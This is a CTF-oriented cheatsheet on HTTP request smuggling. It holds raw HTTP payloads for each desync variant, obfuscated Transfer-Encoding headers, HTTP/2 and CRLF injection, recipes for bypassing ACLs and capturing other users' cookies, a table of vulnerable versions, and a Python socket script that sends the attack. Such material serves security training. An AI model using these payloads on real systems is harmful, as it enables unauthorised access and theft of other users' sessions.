# HTTP Request Smuggling — CTF cheatsheet

Deep reference: [PortSwigger KB](../../../04-portswigger-kb/HTTP-request-smuggling/) ·
[writeup](../../../02-writeups/web/writeups/request-smuggling.md) ·
[PATT](../../../05-PayloadsAllTheThings/Request%20Smuggling/README.md)

**Idea:** front-end (proxy/CDN/WAF) and back-end disagree on where one request ends.
The leftover bytes become the *start of the next request* on the shared back-end connection.

## 0. When to suspect it (CTF tells)

- Challenge ships **two servers**: nginx/haproxy/varnish/ATS/mitmproxy/custom proxy **in front of** gunicorn/node/go/php.
- The proxy config **blocks a path** (`/admin`, `/flag`, `deny all`, ACL on `Host`/IP) but the app serves it.
- An old pinned version in the Dockerfile (`haproxy:2.0.5`, `gunicorn==20.0.4`, `node:14`). → search the version first, see §8.
- A bot/admin visits on the **same back-end connection pool** → steal its request.
- Custom proxy written in Python/Go/Node that parses headers by hand → read its parser for `Content-Length`, `Transfer-Encoding`, `\n` vs `\r\n`, duplicate headers.

## 1. Variants at a glance

| Name | Front uses | Back uses | Notes |
|---|---|---|---|
| CL.TE | Content-Length | Transfer-Encoding | classic |
| TE.CL | Transfer-Encoding | Content-Length | classic |
| TE.TE | both TE, one can be fooled by obfuscation | | becomes CL.TE or TE.CL |
| CL.0 | Content-Length | ignores body (CL = 0) | static files, redirects, some POST-less routes |
| H2.CL | HTTP/2 length (frames) | Content-Length after downgrade | needs HTTP/2 front → HTTP/1.1 back |
| H2.TE | HTTP/2 length | Transfer-Encoding after downgrade | |
| H2 CRLF | — | — | `\r\n` inside an H2 header name/value → header/request injection |
| Client-side desync | — | — | browser-powered, victim's own connection (CL.0 on the front itself) |
| h2c / WebSocket upgrade | — | — | tunnel past proxy ACLs, §7 |

## 2. Detect — timing (safe first)

Burp: **Repeater → uncheck "Update Content-Length"**, HTTP/1.1, show non-printables (`\r\n`).
Run the CL.TE probe **first** (the TE.CL probe disrupts other users if the target is CL.TE).

**CL.TE** — back-end waits for the next chunk → timeout:

```http
POST / HTTP/1.1
Host: TARGET
Transfer-Encoding: chunked
Content-Length: 4

1
A
X
```

**TE.CL** — back-end waits for more body → timeout:

```http
POST / HTTP/1.1
Host: TARGET
Transfer-Encoding: chunked
Content-Length: 6

0

X
```

## 3. Confirm — differential response

Send the attack, then a normal request. The normal one gets the poisoned answer.

**CL.TE** (second request sees `GPOST` → "Unrecognized method"):

```http
POST / HTTP/1.1
Host: TARGET
Content-Length: 6
Transfer-Encoding: chunked

0

G
```

**TE.CL** (needs the trailing `\r\n\r\n` after `0`):

```http
POST / HTTP/1.1
Host: TARGET
Content-Length: 4
Transfer-Encoding: chunked

5c
GPOST / HTTP/1.1
Content-Type: application/x-www-form-urlencoded
Content-Length: 15

x=1
0


```

Chunk size = hex length of the smuggled block (from `GPOST` to the end of `x=1`, CRLFs included).
`Content-Length: 4` covers `5c\r\n`.

**CL.0** — pick an endpoint that ignores bodies (`/static/x.js`, a redirect, `/favicon.ico`):

```http
POST /static/app.js HTTP/1.1
Host: TARGET
Content-Length: <len of the smuggled prefix below>
Connection: keep-alive

GET /404-marker HTTP/1.1
X: y
```

Then on the **same connection** send `GET /`. If you get the 404-marker response → CL.0.
Burp: put both in a tab group → *Send group (single connection)*.

## 4. TE.TE — obfuscate `Transfer-Encoding` so one side ignores it

```
Transfer-Encoding: xchunked
Transfer-Encoding : chunked
Transfer-Encoding: chunked
Transfer-Encoding: x
Transfer-Encoding:[tab]chunked
[space]Transfer-Encoding: chunked
X: X[\n]Transfer-Encoding: chunked
Transfer-Encoding
: chunked
Transfer-Encoding: chunked, identity
Transfer-Encoding: "chunked"
Transfer-Encoding:\x0bchunked
Transfer-encoding: CHUNKED
Content-Length: 5\r\nContent-Length: 0        (duplicate CL, CL.CL)
Content-Length: +5   /   Content-Length: 5 , 0   /   Content-Length: 0x5
```

Also try: bare `\n` line endings, `\r` alone, header folding (leading space on next line),
chunk extensions (`5;ext=x`), oversized chunk-size digits, `Content-Length` in a trailer.

## 5. HTTP/2 downgrade

Burp Repeater: Inspector → set protocol HTTP/2; **Allow HTTP/2 ALPN override**; add headers in the Inspector so CRLF survives.

**H2.CL** — front ignores CL in H2, back trusts it:

```http
POST / HTTP/2
Host: TARGET
Content-Length: 0

GET /admin HTTP/1.1
Host: TARGET
X: y
```

**H2.TE**:

```http
POST / HTTP/2
Host: TARGET
Transfer-Encoding: chunked

0

GET /admin HTTP/1.1
Host: TARGET
X: y
```

**H2 CRLF injection** (header value, set in Inspector with Shift+Enter):

```
foo: bar\r\nTransfer-Encoding: chunked
foo: bar\r\n\r\nGET /admin HTTP/1.1\r\nHost: TARGET       (full request splitting)
```

Also inject through pseudo-headers: `:path: / HTTP/1.1\r\nHost: x\r\n\r\nGET /admin`, `:method`, `:authority`, `:scheme: https://evil/`.

**Request tunnelling** (no connection reuse between users): smuggle inside one request and read the nested response.
Use `HEAD` so the front reads only CL bytes of the *smuggled* response → leaks the internal response/headers.

**Response queue poisoning**: smuggle a *complete* second request → responses go out of sync → you receive the next user's response (session cookies). Send, wait, then poll with plain requests.

## 6. Exploitation recipes

**Bypass front-end ACL** (CL.TE):

```http
POST / HTTP/1.1
Host: TARGET
Content-Length: <len of everything after the blank line>
Transfer-Encoding: chunked

0

GET /admin HTTP/1.1
Host: localhost
Content-Type: application/x-www-form-urlencoded
Content-Length: 10

x=
```

The trailing `x=` body swallows the next request's first line so it does not break parsing.
If the app complains about duplicate headers, that swallow trick is what fixes it.

**Reveal headers the front adds** (`X-Forwarded-For`, internal auth header): smuggle a POST to an endpoint that reflects a parameter, with the reflected parameter **last** and a `Content-Length` larger than your body → the next request's rewritten headers land in the reflection.

**Capture another user's request** (cookies): smuggle a POST that *stores* data (comment, profile, note) with the stored field last and `Content-Length: 400+`. The victim's request is appended and saved. Raise CL until you see the `Cookie:` line; too high → timeout.

```http
0

POST /comment HTTP/1.1
Host: TARGET
Cookie: session=YOURS
Content-Type: application/x-www-form-urlencoded
Content-Length: 600

csrf=TOKEN&postId=1&name=a&comment=
```

**Deliver reflected XSS / header-based XSS** with no victim interaction: smuggle the request carrying the payload (e.g. in `User-Agent`); the next visitor receives it.

**Open redirect → JS hijack**: smuggle `GET /dir` with `Host: evil` when the server 301s to `http://<Host>/dir/`; victim's script import follows it.

**Cache poisoning / deception via smuggling**: smuggle so the response to the victim's *static* URL is your redirect or a private page → cache stores it. See [cache-attacks.md](cache-attacks.md).

## 7. Upgrade tunnels (bypass proxy path rules without a desync)

**h2c smuggling** — proxy forwards `Upgrade: h2c`, back-end speaks cleartext HTTP/2, proxy then stops inspecting:

```http
GET / HTTP/1.1
Host: TARGET
Upgrade: h2c
HTTP2-Settings: AAMAAABkAAQCAAAAAAIAAAAA
Connection: Upgrade, HTTP2-Settings
```

Tool: `h2csmuggler.py -x https://TARGET/ http://TARGET/admin` (BishopFox).

**WebSocket smuggling** — fake an upgrade the proxy believes but the back-end rejects (e.g. wrong `Sec-WebSocket-Version: 1337`, or an SSRF-able endpoint that returns `101`). Proxy switches to raw TCP tunnel → send any HTTP request down it, ACLs skipped.

## 8. Known-version shortcuts (from memory — confirm with one search before investing)

| Stack | Bug | What to send |
|---|---|---|
| HAProxy < 2.0.6 (CVE-2019-18277) | `Transfer-Encoding:\x0bchunked` not recognised by HAProxy, accepted by gunicorn | CL.TE |
| HAProxy 2.0–2.5 (CVE-2021-40346) | integer overflow in header-name length → hidden `Content-Length` | CL smuggle past ACL |
| gunicorn ≤ 20.0.4 | `Sec-WebSocket-Key1` header makes gunicorn read an 8-byte body regardless of CL | body-length confusion behind any proxy |
| Apache 2.4.0–2.4.55 (CVE-2023-25690) | `RewriteRule`/`ProxyPassMatch` with user data → CRLF → request splitting | `%0d%0a` in the rewritten path |
| Node.js llhttp (CVE-2022-32213/14/15, CVE-2023-30589) | lenient TE parsing, bare `\r` as delimiter | TE obfuscation, CR-only line ends |
| waitress < 1.4 (CVE-2019-16785/86/89) | bare LF, bad TE handling | CL.TE / TE.CL |
| mitmproxy < 7.0.3 / < 8.0 (CVE-2021-39214, CVE-2022-24766) | whitespace / malformed header names | TE smuggle |
| nginx `return 30x …$uri` / `proxy_pass …$uri` | `$uri` is decoded → `%0d%0a` header injection / response splitting | CRLF in path |

Search line that usually lands it: `"<proxy> <version>" "<backend> <version>" request smuggling`.

## 9. Raw socket template (Burp-free, exact bytes)

```python
import socket, ssl

def send(host, port, raw, tls=False, read=4096, timeout=5):
    s = socket.create_connection((host, port), timeout=timeout)
    if tls:
        ctx = ssl.create_default_context(); ctx.check_hostname = False; ctx.verify_mode = ssl.CERT_NONE
        s = ctx.wrap_socket(s, server_hostname=host)
    s.sendall(raw)
    out = b""
    try:
        while True:
            d = s.recv(read)
            if not d: break
            out += d
    except socket.timeout:
        pass
    s.close()
    return out

smuggled = b"GET /admin HTTP/1.1\r\nHost: localhost\r\nContent-Length: 5\r\n\r\nx="
body = b"0\r\n\r\n" + smuggled
req = (b"POST / HTTP/1.1\r\nHost: TARGET\r\n"
       b"Content-Length: " + str(len(body)).encode() + b"\r\n"
       b"Transfer-Encoding: chunked\r\n\r\n" + body)
# pipeline a follow-up on the same connection to read the poisoned response
print(send("TARGET", 80, req + b"GET / HTTP/1.1\r\nHost: TARGET\r\n\r\n").decode(errors="replace"))
```

TE.CL chunk size helper: `hex(len(smuggled))[2:]`.

## 10. Why it "doesn't work" — checklist

- Burp rewrote `Content-Length` → untick *Update Content-Length*.
- Missing final `\r\n\r\n` after the `0` chunk (TE.CL).
- Front and back don't reuse connections → use tunnelling (§5) or CL.0 on a single connection.
- You tested over HTTP/2 end-to-end → force HTTP/1.1, or use H2.CL/H2.TE.
- Smuggled request has no body-swallowing header → next request's first line breaks it; add `X: y` (no CRLF after) or a `Content-Length` + `x=`.
- Front normalises `Transfer-Encoding` → try CL.0, duplicate CL, or an upgrade tunnel.
- Timing probe never times out → front validates both headers; move to H2 or version-specific bugs.
